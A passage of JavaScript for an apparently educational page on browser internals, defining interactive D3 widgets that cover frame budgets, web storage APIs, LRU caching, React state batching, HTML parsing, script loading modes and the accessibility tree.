  const draw=()=>{b.querySelector('#fr-j').textContent=js+' ms';const budget=1000/hz,style=2.5,lay=3,paint=2,total=js+style+lay+paint;const scale=Math.max(45,total+5);
    const frames=Math.ceil(total/budget),fps=Math.min(hz,Math.round(1000/(frames*budget)));
    out.innerHTML=`<div style="position:relative;margin:14px 0 6px">${[0,1,2,3].map(i=>{const jitter=[0,1.5,-1,0.5][i];const j=Math.max(0,js+jitter),tt=j+style+lay+paint;return `<div class="lane"><span>Frame ${i+1}</span><div class="track" style="height:24px;background:var(--soft)"><div class="seg" style="left:0;width:${j/scale*100}%;background:var(--c3)"></div><div class="seg" style="left:${j/scale*100}%;width:${style/scale*100}%;background:var(--c1)"></div><div class="seg" style="left:${(j+style)/scale*100}%;width:${lay/scale*100}%;background:var(--c4)"></div><div class="seg" style="left:${(j+style+lay)/scale*100}%;width:${paint/scale*100}%;background:var(--c2)"></div><div class="mark" style="left:${budget/scale*100}%"></div></div><span class="mono" style="width:58px;text-align:right;font-size:12.5px;color:${tt>budget?'var(--bad)':'var(--ok)'}">${tt.toFixed(1)}ms</span></div>`}).join('')}</div>
    <div class="legend" style="color:var(--mute)"><span><i style="border-color:var(--c3)"></i>JS</span><span><i style="border-color:var(--c1)"></i>Style</span><span><i style="border-color:var(--c4)"></i>Layout</span><span><i style="border-color:var(--c2)"></i>Paint + composite</span></div>
    <div class="metric"><div><span>Work per frame</span><b>${total.toFixed(1)} ms</b></div><div><span>Budget</span><b>${budget.toFixed(1)} ms</b></div><div><span>Effective frame rate</span><b style="color:${fps<hz?'var(--bad)':'var(--ok)'}">~${fps} fps</b></div></div><div class="step-note">${total<=budget?'Within budget: smooth.':js>=50?'Over 50 ms of JS is a long task: input waits, and INP suffers.':'Over budget: the browser misses the deadline, so this frame is shown late and the animation stutters. Break up the work, yield, or move it to a worker.'}</div>`;};
  draw();
};

VIZ.livestore=el=>{
  const b=hd(el,'Live storage console','Each button calls the real API in this page. Errors are shown, not hidden.');
  const log=document.createElement('div');log.className='seq';
  const w=(k,m,bad)=>{log.insertAdjacentHTML('afterbegin',`<div><b style="color:${bad?'var(--bad)':'var(--acc2)'}">${esc(k)}</b><span class="mono" style="font-size:13px;overflow-wrap:anywhere">${esc(m)}</span></div>`);while(log.children.length>8)log.lastChild.remove();};
  const A={
    ls:()=>{const n=(+localStorage.getItem('demo-visits')||0)+1;localStorage.setItem('demo-visits',String(n));w('localStorage',`demo-visits = "${n}" (a string, survives reloads)`);},
    ss:()=>{const n=(+sessionStorage.getItem('demo-tab')||0)+1;sessionStorage.setItem('demo-tab',String(n));w('sessionStorage',`demo-tab = "${n}" (this tab only)`);},
    ck:()=>{document.cookie='demo=hello-'+Date.now()%1000+'; Max-Age=3600; SameSite=Lax; Path=/';w('document.cookie',document.cookie||'(empty: cookies blocked here, or none readable by JS)');},
    big:()=>{try{localStorage.setItem('demo-big','x'.repeat(6*1024*1024));w('quota','6 MB stored?! This browser has a large quota.');}catch(e){w('quota',e.name+': '+e.message.slice(0,80),true);}finally{try{localStorage.removeItem('demo-big')}catch(e){}}},
    idb:()=>{const r=indexedDB.open('demo-db',1);r.onupgradeneeded=()=>r.result.createObjectStore('notes',{autoIncrement:true});r.onerror=()=>w('IndexedDB',String(r.error),true);
      r.onsuccess=()=>{const db=r.result,tx=db.transaction('notes','readwrite'),st=tx.objectStore('notes');st.add({text:'note',at:new Date(),tags:['a','b']});const c=st.count();c.onsuccess=()=>w('IndexedDB',`stored a structured object (Date, array kept). Records: ${c.result}`);tx.oncomplete=()=>db.close();};},
    est:async()=>{if(!navigator.storage||!navigator.storage.estimate)return w('estimate','navigator.storage.estimate() not available',true);const e=await navigator.storage.estimate();w('estimate',`usage ${(e.usage/1024).toFixed(1)} KB of quota ${(e.quota/1024/1024).toFixed(0)} MB`);},
    clr:()=>{['demo-visits'].forEach(k=>localStorage.removeItem(k));sessionStorage.removeItem('demo-tab');document.cookie='demo=; Max-Age=0; Path=/';try{indexedDB.deleteDatabase('demo-db')}catch(e){}w('cleared','Demo keys removed from every store');}
  };
  const c=document.createElement('div');c.className='ctrls';
  c.innerHTML=[['ls','localStorage +1'],['ss','sessionStorage +1'],['ck','Set a cookie'],['idb','IndexedDB add'],['big','Try to store 6 MB'],['est','Storage estimate'],['clr','Clear demo data']].map(x=>`<button class="btn" data-a="${x[0]}">${x[1]}</button>`).join('');
  c.onclick=async e=>{const t=e.target.closest('button');if(!t)return;try{await A[t.dataset.a]();}catch(err){w(t.textContent,(err.name||'Error')+': '+String(err.message||err).slice(0,90),true);}};
  b.appendChild(c);b.appendChild(log);
};

VIZ.lru=el=>{
  const b=hd(el,'LRU cache simulator','Request keys. Hits move the key to the most-recent end; misses insert it and evict the least recently used when full.');
  let cap=3,m=new Map(),hit=0,miss=0;const log=document.createElement('div');log.className='seq';
  const c=document.createElement('div');c.className='ctrls';c.innerHTML='<span class="lbl">Request</span>'+['A','B','C','D','E'].map(k=>`<button class="btn mono" data-k="${k}" style="min-width:48px">${k}</button>`).join('')+'<button class="btn" data-a="reset">Reset</button>';
  const s=document.createElement('label');s.className='lbl';s.innerHTML='Capacity: <b id="lru-c">3</b><input type="range" min="2" max="5" value="3">';
  const row=document.createElement('div');const met=document.createElement('div');met.className='metric';
  const draw=(hl,ev)=>{b.querySelector('#lru-c').textContent=cap;const keys=[...m.keys()];
    row.innerHTML=`<div style="display:flex;align-items:center;gap:8px;flex-wrap:wrap;margin:10px 0"><span class="lbl">least recent</span>${Array.from({length:cap},(x,i)=>{const k=keys[i];return `<div class="chip mono${k===hl?' ok':''}" style="min-width:56px;text-align:center;font-size:16px;${k?'':'opacity:.4'}">${k||'·'}</div>`}).join('<span class="arw">→</span>')}<span class="lbl">most recent</span>${ev?`<span class="badge bad">evicted ${ev}</span>`:''}</div>`;
    met.innerHTML=`<div><span>Hits</span><b style="color:var(--ok)">${hit}</b></div><div><span>Misses</span><b style="color:var(--bad)">${miss}</b></div><div><span>Hit ratio</span><b>${hit+miss?Math.round(hit/(hit+miss)*100):0}%</b></div>`;};
  c.onclick=e=>{const t=e.target.closest('button');if(!t)return;if(t.dataset.a){m=new Map();hit=miss=0;log.innerHTML='';draw();return;}
    const k=t.dataset.k;let ev=null;if(m.has(k)){hit++;const v=m.get(k);m.delete(k);m.set(k,v);log.insertAdjacentHTML('afterbegin',`<div><b style="color:var(--ok)">get(${k})</b><span>hit, moved to most recent</span></div>`);}
    else{miss++;m.set(k,1);if(m.size>cap){ev=m.keys().next().value;m.delete(ev);}log.insertAdjacentHTML('afterbegin',`<div><b style="color:var(--bad)">get(${k})</b><span>miss, fetched and inserted${ev?'; evicted '+ev+' (least recently used)':''}</span></div>`);}
    while(log.children.length>6)log.lastChild.remove();draw(k,ev);};
  s.querySelector('input').oninput=e=>{cap=+e.target.value;while(m.size>cap)m.delete(m.keys().next().value);draw();};
  b.appendChild(c);b.appendChild(s);b.appendChild(row);b.appendChild(met);b.appendChild(log);draw();
};

VIZ.batching=el=>{
  const b=hd(el,'Batching and updater functions','Each button runs a click handler that calls the setter three times. Compare the final count and how many renders happen.');
  let count=0,renders=1,legacy=false;
  const t=document.createElement('div');t.className='ctrls';t.innerHTML='<label class="toggle"><input type="checkbox"> Simulate React 17 (no batching outside events)</label>';t.querySelector('input').onchange=e=>{legacy=e.target.checked;};b.appendChild(t);
  const c=document.createElement('div');c.className='ctrls';
  c.innerHTML='<button class="btn" data-a="v">setCount(count + 1) ×3</button><button class="btn" data-a="f">setCount(c =&gt; c + 1) ×3</button><button class="btn" data-a="t">×3 inside setTimeout</button><button class="btn" data-a="r">Reset</button>';b.appendChild(c);
  const out=document.createElement('div');b.appendChild(out);
  const draw=(q,n)=>{out.innerHTML=`<div class="metric"><div><span>count</span><b style="font-size:28px;color:var(--acc)">${count}</b></div><div><span>Total renders</span><b style="font-size:28px">${renders}</b></div></div>${q?`<div class="seq">${q.map((x,i)=>`<div><b>update ${i+1}</b><span class="mono" style="font-size:13px">${esc(x)}</span></div>`).join('')}</div>`:''}${n?`<div class="step-note">${esc(n)}</div>`:''}`;};
  c.onclick=e=>{const a=e.target.closest('button');if(!a)return;const k=a.dataset.a,s=count;
    if(k==='r'){count=0;renders=1;draw(null,'Reset.');return;}
    if(k==='v'){count=s+1;renders++;draw([`setCount(${s} + 1) → queue "replace with ${s+1}"`,`setCount(${s} + 1) → queue "replace with ${s+1}"`,`setCount(${s} + 1) → queue "replace with ${s+1}"`],`All three read count = ${s} from this render’s snapshot, so the result is ${s+1}, not ${s+3}. One batched render.`);}
    else if(k==='f'){count=s+3;renders++;draw([`c => c + 1 → ${s} becomes ${s+1}`,`c => c + 1 → ${s+1} becomes ${s+2}`,`c => c + 1 → ${s+2} becomes ${s+3}`],'Updater functions are queued and applied in order to the latest value. One batched render, correct result.');}
    else{if(legacy){count=s+1;renders+=3;draw([`render with ${s+1}`,`render with ${s+1}`,`render with ${s+1}`],'React 17 outside an event handler: each setter rendered synchronously, so 3 renders. The closure still held the old count, so the value is only +1.');}
      else{count=s+1;renders++;draw([`queue "replace with ${s+1}"`,`queue "replace with ${s+1}"`,`queue "replace with ${s+1}"`],'React 18+ batches automatically everywhere, including timeouts, promises and native handlers. One render. Use c => c + 1 if you want +3.');}}
  };
  draw(null,'Start with count = 0 and 1 render (the mount).');
};
const nodeW=t=>Math.max(44,t.length*7.4+18);
VIZ.parseanim=el=>{
  const b=hd(el,'Animated: the parser builds a tree','Press Play, or scrub. Watch characters get consumed, tokens get emitted, the stack of open elements grow and shrink, and nodes attach to the tree. Amber nodes are created by the parser itself.');
  const src='<body><h1>Hi</h1><p>Text</p></body>';
  const N=(id,p,l,ty)=>({id,p,l,ty});
  const base=[N('doc',null,'#document','doc')];
  const n1=base.concat([N('html','doc','html','imp'),N('head','html','head','imp'),N('body','html','body','el')]);
  const n2=n1.concat([N('h1','body','h1','el')]),n3=n2.concat([N('t1','h1','"Hi"','txt')]),n5=n3.concat([N('p','body','p','el')]),n6=n5.concat([N('t2','p','"Text"','txt')]);
  const S=[
    {a:0,z:0,tok:'waiting for bytes',st:[],nd:base,cap:'The response starts streaming. The parser has an empty <b>#document</b> and its tokenizer is in the <b>data state</b>.'},
    {a:0,z:6,tok:'StartTag: body',st:['html','body'],nd:n1,cap:'The tokenizer emits <b>StartTag body</b>. No html or head was written, so the tree builder <b>creates them itself</b> (amber) before inserting body. Your source never contains these elements, but your DOM always does.',t:3200},
    {a:6,z:10,tok:'StartTag: h1',st:['html','body','h1'],nd:n2,cap:'<b>StartTag h1</b> creates an element, appends it to the current node (body) and pushes it onto the <b>stack of open elements</b>.'},
    {a:10,z:12,tok:'Character: "Hi"',st:['html','body','h1'],nd:n3,cap:'Character tokens become a <b>Text node</b> inside the current node, the top of the stack.'},
    {a:12,z:17,tok:'EndTag: h1',st:['html','body'],nd:n3,cap:'<b>EndTag h1</b> pops h1 off the stack. The current node is body again.'},
    {a:17,z:20,tok:'StartTag: p',st:['html','body','p'],nd:n5,cap:'<b>StartTag p</b>: same routine. If a block element such as div arrived now, the spec would <b>auto-close this p</b> first.'},
    {a:20,z:24,tok:'Character: "Text"',st:['html','body','p'],nd:n6,cap:'Another text node, appended to p.'},
    {a:24,z:28,tok:'EndTag: p',st:['html','body'],nd:n6,cap:'p is popped. Throughout, the browser may already have painted the h1, because parsing is incremental.'},
    {a:28,z:35,tok:'EndTag: body',st:['html'],nd:n6,cap:'body closes. The insertion mode switches to "after body". Stray content after this point still gets moved into body.'},
    {a:35,z:35,tok:'EOF',st:[],nd:n6,cap:'End of file: the stack empties, the document is complete, deferred scripts run, then <b>DOMContentLoaded</b> fires.',t:3000}];
  const COL={doc:'var(--mute)',el:'var(--c1)',imp:'var(--c4)',txt:'var(--c2)'};
  stepPlayer(b,{h:420,states:S,render:(svg,s,d,W)=>{
    const wide=W>=560,fs=Math.min(15,(W-40)/(src.length*0.62)),cw=fs*0.602,sx=20;
    let g=svg.selectAll('g.src').data([0]).join('g').attr('class','src');
    g.selectAll('rect').data([0]).join('rect').attr('y',14).attr('height',fs+12).attr('rx',4).attr('fill','var(--c4)').attr('opacity',.35).transition().duration(d).attr('x',sx+s.a*cw-2).attr('width',Math.max(0,(s.z-s.a)*cw+4));
    const tx=g.selectAll('text').data([0]).join('text').attr('class','mono').attr('x',sx).attr('y',20+fs).attr('font-size',fs).style('font-family','JetBrains Mono,monospace');
    tx.selectAll('tspan').data([src.slice(0,s.z),src.slice(s.z)]).join('tspan').text(t=>t).attr('fill',(t,i)=>i?'var(--mute)':'var(--ink)').attr('font-weight',(t,i)=>i?400:600);
    const tg=svg.selectAll('g.tok').data([s.tok],k=>k).join(en=>{const e=en.append('g').attr('class','tok').attr('opacity',0);e.append('rect').attr('rx',14).attr('height',28).attr('fill','var(--band)');e.append('text').attr('fill','#fff').attr('font-size',13.5).attr('class','mono').style('font-family','JetBrains Mono,monospace').attr('y',19);e.transition().duration(d).attr('opacity',1);return e;},up=>up,ex=>ex.transition().duration(d/2).attr('opacity',0).remove());
    tg.attr('transform',`translate(${sx},${36+fs})`);tg.select('text').text(t=>'token → '+t).attr('x',12);tg.select('rect').attr('width',t=>('token → '+t).length*8.2+24);
    const top=wide?96+fs:88+fs;
    svg.selectAll('text.sth').data([0]).join('text').attr('class','sth').attr('x',sx).attr('y',top).attr('font-size',12.5).attr('fill','var(--mute)').text('Stack of open elements');
    const stk=svg.selectAll('g.stk').data(s.st,k=>k).join(en=>{const e=en.append('g').attr('class','stk').attr('opacity',0);e.append('rect').attr('width',wide?120:78).attr('height',28).attr('rx',6);e.append('text').attr('x',10).attr('y',19).attr('font-size',13).attr('class','mono').style('font-family','JetBrains Mono,monospace');return e;},up=>up,ex=>ex.transition().duration(d).attr('opacity',0).remove());
    stk.select('text').text(k=>k).attr('fill',(k,i)=>i===s.st.length-1?'#fff':'var(--ink)');
    stk.select('rect').attr('fill',(k,i)=>i===s.st.length-1?'var(--c3)':'var(--panel)').attr('stroke','var(--line)');
    stk.transition().duration(d).attr('opacity',1).attr('transform',(k,i)=>wide?`translate(${sx},${top+12+(s.st.length-1-i)*34})`:`translate(${sx+i*86},${top+10})`);
    const tx0=wide?170:20,ty0=wide?top:top+56,tw=W-tx0-20,th=420-ty0-30;
    const root=d3.stratify().id(n=>n.id).parentId(n=>n.p)(s.nd);d3.tree().size([tw,th-20]).separation((a,c)=>a.parent===c.parent?1:1.3)(root);
    const P=new Map(root.descendants().map(n=>[n.id,n]));
    svg.selectAll('path.lk').data(root.links(),l=>l.target.id).join(en=>en.append('path').attr('class','lk').attr('fill','none').attr('stroke','var(--line)').attr('stroke-width',2).attr('opacity',0),up=>up,ex=>ex.remove())
      .transition().duration(d).attr('opacity',1).attr('d',l=>`M${tx0+l.source.x},${ty0+l.source.y+14}C${tx0+l.source.x},${ty0+(l.source.y+l.target.y)/2} ${tx0+l.target.x},${ty0+(l.source.y+l.target.y)/2} ${tx0+l.target.x},${ty0+l.target.y-14}`);
    const nd=svg.selectAll('g.nd').data(root.descendants(),n=>n.id).join(en=>{const e=en.append('g').attr('class','nd').attr('opacity',0).attr('transform',n=>`translate(${tx0+(n.parent?n.parent.x:n.x)},${ty0+(n.parent?n.parent.y:n.y)})`);e.append('rect').attr('y',-14).attr('height',28).attr('rx',7);e.append('text').attr('y',5).attr('text-anchor','middle').attr('font-size',13).attr('class','mono').style('font-family','JetBrains Mono,monospace');return e;},up=>up,ex=>ex.remove());
    nd.select('rect').attr('x',n=>-nodeW(n.data.l)/2).attr('width',n=>nodeW(n.data.l)).attr('fill',n=>n.data.ty==='txt'?'var(--panel)':`color-mix(in srgb, ${COL[n.data.ty]} 18%, var(--panel))`).attr('stroke',n=>COL[n.data.ty]).attr('stroke-dasharray',n=>n.data.ty==='txt'?'4 3':null).attr('stroke-width',1.5);
    nd.select('text').text(n=>n.data.ty==='txt'||n.data.ty==='doc'?n.data.l:'<'+n.data.l+'>');
    nd.transition().duration(d).attr('opacity',1).attr('transform',n=>`translate(${tx0+n.x},${ty0+n.y})`);
  }});
};

VIZ.domlive=el=>{
  const b=hd(el,'Live DOM explorer: your browser’s real parser','Type any HTML. It’s parsed by the browser’s own HTML parser (DOMParser), and the resulting tree is drawn with D3. Amber means the parser added an element you never wrote; dashed means a text node.');
  if(!HAS_D3())return noD3(b);
  const P={valid:'<h1>Hello</h1>\n<p>Hi <b>there</b></p>',bad:'<p><div>Hi</div></p>',table:'<table><tr><td>A</td><td>B</td></tr></table>',links:'<a href="/a">One <a href="/b">Two</a></a>',form:'<form><form><input name="q"></form></form>'};
  const N={valid:'html, head and body are added even though you never wrote them.',bad:'The div closes the open p, and the stray </p> becomes a second empty p.',table:'tr is moved into an implied tbody.',links:'Nested links are illegal: the parser closes the first a before opening the second.',form:'Nested forms are ignored: the inner form tag is dropped.'};
  b.insertAdjacentHTML('beforeend',`<div class="ctrls"><span class="lbl">Presets</span>${Object.keys(P).map(k=>`<button class="btn" data-p="${k}">${{valid:'Valid',bad:'p > div',table:'table without tbody',links:'nested links',form:'nested forms'}[k]}</button>`).join('')}</div><textarea class="dl-in" spellcheck="false" aria-label="HTML to parse" style="width:100%;min-height:90px;font:14px/1.6 'JetBrains Mono',monospace;padding:10px 12px;border:1px solid var(--line);border-radius:10px;background:var(--bg);color:var(--ink)"></textarea><div class="anim" style="margin-top:10px"><svg width="100%"></svg></div><div class="step-note dl-n"></div>`);
  const ta=b.querySelector('.dl-in'),svg=d3.select(b.querySelector('svg')),note=b.querySelector('.dl-n'),fig=b.querySelector('.anim');
  ta.value=P.valid;let first=true,custom='';
  const draw=()=>{const s=ta.value,doc=new DOMParser().parseFromString(s,'text/html');let count=0;
    const wrote=t=>new RegExp('<'+t+'[\\s>]','i').test(s);
    const conv=(n,id)=>{count++;if(n.nodeType===3){const t=n.textContent.replace(/\s+/g,' ').trim();return{id,l:'"'+(t.length>14?t.slice(0,13)+'…':t)+'"',ty:'txt',children:[]};}
      if(n.nodeType===8)return{id,l:'<!-- -->',ty:'txt',children:[]};
      const tag=n.tagName.toLowerCase();const imp=['html','head','body','tbody'].includes(tag)&&!wrote(tag);
      const kids=[...n.childNodes].filter(c=>c.nodeType===1||c.nodeType===8||(c.nodeType===3&&c.textContent.trim()));
      return{id,l:'<'+tag+'>',ty:imp?'imp':'el',children:count>120?[]:kids.map((c,i)=>conv(c,id+'.'+i))};};
    const data=conv(doc.documentElement,'r');const root=d3.hierarchy(data);
    const W=fig.clientWidth||600,leaves=root.leaves().length,depth=root.height,H=Math.max(160,leaves*34+30);
    const colW=Math.min(150,(W-90)/Math.max(1,depth));d3.tree().size([H-30,colW*depth])(root);
    svg.attr('height',H);const ox=50,oy=15,dur=first?0:450;first=false;
    svg.selectAll('path').data(root.links(),l=>l.target.data.id).join(en=>en.append('path').attr('fill','none').attr('stroke','var(--line)').attr('stroke-width',2).attr('opacity',0),up=>up,ex=>ex.transition().duration(200).attr('opacity',0).remove())
      .transition().duration(dur).attr('opacity',1).attr('d',l=>`M${ox+l.source.y},${oy+l.source.x}C${ox+(l.source.y+l.target.y)/2},${oy+l.source.x} ${ox+(l.source.y+l.target.y)/2},${oy+l.target.x} ${ox+l.target.y},${oy+l.target.x}`);
    const g=svg.selectAll('g.n').data(root.descendants(),n=>n.data.id+n.data.l).join(en=>{const e=en.append('g').attr('class','n').attr('opacity',0).attr('transform',n=>`translate(${ox+n.y},${oy+n.x})`);e.append('rect').attr('y',-13).attr('height',26).attr('rx',7);e.append('text').attr('y',5).attr('text-anchor','middle').attr('font-size',12.5).style('font-family','JetBrains Mono,monospace');return e;},up=>up,ex=>ex.transition().duration(200).attr('opacity',0).remove());
    const C={el:'var(--c1)',imp:'var(--c4)',txt:'var(--c2)'};
    g.select('rect').attr('x',n=>-Math.min(colW-8,nodeW(n.data.l))/2).attr('width',n=>Math.min(colW-8,nodeW(n.data.l))).attr('fill',n=>n.data.ty==='txt'?'var(--panel)':`color-mix(in srgb, ${C[n.data.ty]} 18%, var(--panel))`).attr('stroke',n=>C[n.data.ty]).attr('stroke-dasharray',n=>n.data.ty==='txt'?'4 3':null).attr('stroke-width',1.5);
    g.select('text').text(n=>{const mx=Math.floor((colW-14)/7.2);return n.data.l.length>mx?n.data.l.slice(0,mx-1)+'…':n.data.l;}).attr('fill','var(--ink)');
    g.transition().duration(dur).attr('opacity',1).attr('transform',n=>`translate(${ox+n.y},${oy+n.x})`);
    note.textContent=(custom?N[custom]+' ':'')+`${root.descendants().length} nodes. Serialised back: `+doc.body.innerHTML.replace(/\s+/g,' ').slice(0,160);};
  let deb;ta.oninput=()=>{custom='';clearTimeout(deb);deb=setTimeout(draw,300);};
  b.querySelector('.ctrls').onclick=e=>{const t=e.target.closest('[data-p]');if(!t)return;ta.value=P[t.dataset.p];custom=t.dataset.p;draw();};
  const ro=new ResizeObserver(()=>{first=true;draw();});ro.observe(fig);
};

VIZ.scriptsanim=el=>{
  const b=hd(el,'Animated: race the parser','Choose a loading mode, then press Play. The playhead sweeps through about 1.2 seconds of page load. The mini page on the right fills in as HTML is parsed: watch it freeze while scripts block.');
  const D={
    classic:{p:[[0,30],[65,100]],f:[[30,55]],e:[[55,65]],d:100},
    async:{p:[[0,50],[60,100]],f:[[15,50]],e:[[50,60]],d:100},
    defer:{p:[[0,80]],f:[[15,45]],e:[[80,90]],d:92},
    module:{p:[[0,80]],f:[[15,32],[34,50]],e:[[80,90]],d:92}};
  let mode='classic',tp;
  segs(b,'Mode',[['classic','<script>'],['async','async'],['defer','defer'],['module','type="module"']],mode,v=>{mode=v;tp&&tp.replay();});
  const C={p:'var(--c1)',f:'var(--c2)',e:'var(--c3)'},L=[['p','HTML parse'],['f','Download'],['e','Execute']];
  const cov=(segs,T)=>segs.reduce((s,[a,z])=>s+Math.max(0,Math.min(T,z)-a),0);
  tp=timePlayer(b,{h:250,duration:6000,ms:1200,draw:(svg,t,W)=>{
    const d=D[mode],T=t*100,mini=W>=620,x0=104,x1=W-(mini?170:20),sx=v=>x0+(x1-x0)*v/100;
    svg.selectAll('text.ll').data(L).join('text').attr('class','ll').attr('x',12).attr('y',(l,i)=>48+i*52).attr('font-size',13).attr('fill','var(--mute)').text(l=>l[1]);
    svg.selectAll('rect.tr').data(L).join('rect').attr('class','tr').attr('x',x0).attr('y',(l,i)=>30+i*52).attr('width',x1-x0).attr('height',28).attr('rx',6).attr('fill','var(--panel)');
    const segsAll=L.flatMap((l,i)=>d[l[0]].map((s,j)=>({k:l[0]+j,i,c:C[l[0]],a:s[0],z:s[1]})));
    svg.selectAll('rect.sg').data(segsAll,s=>s.k).join('rect').attr('class','sg').attr('rx',6).attr('y',s=>30+s.i*52).attr('height',28).attr('fill',s=>s.c).attr('x',s=>sx(s.a)).attr('width',s=>Math.max(0,sx(Math.min(T,s.z))-sx(s.a)));
    const dcl=T>=d.d;
    svg.selectAll('g.dcl').data([0]).join(en=>{const e=en.append('g').attr('class','dcl');e.append('line').attr('stroke','var(--acc)').attr('stroke-dasharray','5 4').attr('stroke-width',2);e.append('text').attr('font-size',12.5).attr('fill','var(--acc)').attr('text-anchor','end');return e;})
      .attr('opacity',dcl?1:0.15).call(g=>{g.select('line').attr('x1',sx(d.d)).attr('x2',sx(d.d)).attr('y1',22).attr('y2',190);g.select('text').attr('x',sx(d.d)-4).attr('y',210).text('DOMContentLoaded');});
    svg.selectAll('line.ph').data([0]).join('line').attr('class','ph').attr('stroke','var(--ink)').attr('stroke-width',1.5).attr('x1',sx(T)).attr('x2',sx(T)).attr('y1',18).attr('y2',190);
    const pf=cov(d.p,T)/cov(d.p,100),blocked=T<100&&!d.p.some(([a,z])=>T>=a&&T<z)&&T>0&&T<d.p[d.p.length-1][1];
    if(mini){const mx=W-150,lines=10;
      svg.selectAll('rect.pg').data([0]).join('rect').attr('class','pg').attr('x',mx).attr('y',24).attr('width',130).attr('height',170).attr('rx',8).attr('fill','var(--panel)').attr('stroke',blocked?'var(--acc)':'var(--line)').attr('stroke-width',blocked?2:1);
      svg.selectAll('rect.ln').data(d3.range(lines)).join('rect').attr('class','ln').attr('x',mx+12).attr('y',(k)=>38+k*15).attr('height',8).attr('rx',3).attr('width',k=>k===0?70:k%3===2?60:100).attr('fill',k=>k===0?'var(--c1)':'var(--line)').attr('opacity',k=>k/lines<pf?1:0.12);
      svg.selectAll('text.bl').data([0]).join('text').attr('class','bl').attr('x',mx+65).attr('y',212).attr('text-anchor','middle').attr('font-size',12.5).attr('fill',blocked?'var(--acc)':'var(--mute)').text(blocked?'parser blocked':'page '+Math.round(pf*100)+'% parsed');}
  },caption:t=>{const d=D[mode],T=t*100;const inP=d.p.some(([a,z])=>T>=a&&T<z),inF=d.f.some(([a,z])=>T>=a&&T<z),inE=d.e.some(([a,z])=>T>=a&&T<z);
    if(T>=99.5)return mode==='classic'||mode==='async'?'Done. Notice the gap in the purple bar: those milliseconds of parsing were lost to the script.':'Done. Parsing never stopped, and the script ran at the end, in order.';
    if(inE&&!inP)return '<b>Executing the script.</b> Parsing is paused while it runs, because JS can change the DOM.';
    if(inE)return '<b>Executing.</b>';
    if(inF&&!inP)return '<b>Parser blocked.</b> It found a classic script and must wait for the download before it can continue. Nothing new can render.';
    if(inF&&inP)return '<b>Downloading in parallel.</b> The parser keeps building the DOM while the script downloads.';
    if(inP)return '<b>Parsing HTML</b> and building the DOM incrementally.';
    return 'Parsing has finished; waiting on deferred work.';}});
};

VIZ.a11ytree=el=>{
  const b=hd(el,'Animated: DOM to accessibility tree','Step through each element and see what assistive technology receives. Compare "div soup" with semantic HTML.');
  const DS={sem:[['<header>',0,'banner landmark'],['<nav aria-label="Primary">',1,'navigation "Primary"'],['<a href="/">Home</a>',2,'link "Home" · focusable'],['<main>',0,'main landmark'],['<h1>Orders</h1>',1,'heading, level 1 "Orders"'],['<button>Export</button>',1,'button "Export" · focusable'],['<img alt="Sales chart">',1,'image "Sales chart"'],['<footer>',0,'contentinfo landmark']],
    soup:[['<div class="header">',0,null],['<div class="nav">',1,null],['<span onclick=…>Home</span>',2,'text "Home" · not a link, not focusable'],['<div class="main">',0,null],['<div class="title">Orders</div>',1,'text "Orders" · not a heading'],['<div onclick=…>Export</div>',1,'text "Export" · not a button'],['<img src="chart.png">',1,'image "chart.png" (file name read out)'],['<div class="footer">',0,null]]};
  let mode='soup';const host=document.createElement('div');
  segs(b,'Markup',[['soup','Div soup'],['sem','Semantic HTML']],mode,v=>{mode=v;build();});b.appendChild(host);
  const build=()=>{host.innerHTML='';const D=DS[mode];
    const states=[{n:-1,cap:'Left: the DOM you wrote. Right: what a screen reader can perceive. Press Play.'}].concat(D.map((r,i)=>({n:i,cap:r[2]?`<b class="mono">${esc(r[0])}</b> is exposed as <b>${esc(r[2])}</b>.`:`<b class="mono">${esc(r[0])}</b> is a <b>generic</b> container. It isn’t exposed, so a screen reader can’t jump to it.`,t:1800})));
    const ex=D.filter(r=>r[2]).length,lm=D.filter(r=>r[2]&&/landmark|navigation/.test(r[2])).length,foc=D.filter(r=>r[2]&&/· focusable/.test(r[2])).length;
    states.push({n:D.length,cap:mode==='sem'?`Result: <b>${lm} landmarks</b>, a heading to jump to, <b>${foc} focusable controls</b> with names. Fully navigable.`:`Result: <b>0 landmarks, 0 headings, 0 focusable controls</b>. A keyboard user can’t reach Home or Export at all, and the image is announced by its file name.`,t:3500});
    stepPlayer(host,{h:D.length*34+60,states,render:(svg,s,d,W)=>{
      const lx=14,rx=Math.max(W*0.52,W-300),rowY=i=>44+i*34,narrow=W<560,fs=narrow?11.5:13;
      svg.selectAll('text.hd').data(narrow?['DOM','Accessibility tree']:['DOM (what you wrote)','Accessibility tree (what AT gets)']).join('text').attr('class','hd').attr('x',(t,i)=>i?rx:lx).attr('y',22).attr('font-size',12.5).attr('font-weight',700).attr('fill','var(--mute)').text(t=>t);
      const L=svg.selectAll('g.dn').data(D,r=>mode+r[0]).join(en=>{const e=en.append('g').attr('class','dn');e.append('rect').attr('height',26).attr('rx',6);e.append('text').attr('y',17).style('font-family','JetBrains Mono,monospace');return e;});
      L.attr('transform',(r,i)=>`translate(${lx+r[1]*(narrow?10:18)},${rowY(i)-17})`);
      L.select('rect').attr('width',(r)=>Math.min(rx-lx-30-r[1]*18,r[0].length*(fs*0.62)+16)).attr('fill',(r,i)=>i===s.n?'color-mix(in srgb, var(--c4) 30%, var(--panel))':'var(--panel)').attr('stroke',(r,i)=>i<=s.n&&!r[2]?'var(--bad)':'var(--line)');
      L.select('text').attr('x',8).attr('font-size',fs).text(r=>{const mx=Math.floor((rx-lx-46-r[1]*18)/(fs*0.62));return r[0].length>mx?r[0].slice(0,mx-1)+'…':r[0];}).attr('fill',(r,i)=>i<=s.n&&!r[2]?'var(--mute)':'var(--ink)').attr('text-decoration',(r,i)=>i<=s.n&&!r[2]?'line-through':null);
      const vis=D.map((r,i)=>({r,i})).filter(o=>o.r[2]&&o.i<=s.n);
      const R=svg.selectAll('g.an').data(vis,o=>mode+o.i).join(en=>{const e=en.append('g').attr('class','an').attr('opacity',0).attr('transform',o=>`translate(${rx+20},${rowY(o.i)-17})`);e.append('rect').attr('height',26).attr('rx',13);e.append('text').attr('y',17).attr('x',10).attr('font-size',fs);return e;},up=>up,ex=>ex.remove());
      R.select('rect').attr('width',o=>Math.min(W-rx-10,o.r[2].length*(fs*0.56)+20)).attr('fill',o=>/not|file/.test(o.r[2])?'color-mix(in srgb, var(--bad) 14%, var(--panel))':'color-mix(in srgb, var(--c2) 18%, var(--panel))').attr('stroke',o=>/not|file/.test(o.r[2])?'var(--bad)':'var(--c2)');
      R.select('text').text(o=>{const mx=Math.floor((W-rx-24)/(fs*0.56));return o.r[2].length>mx?o.r[2].slice(0,mx-1)+'…':o.r[2];}).attr('fill','var(--ink)');
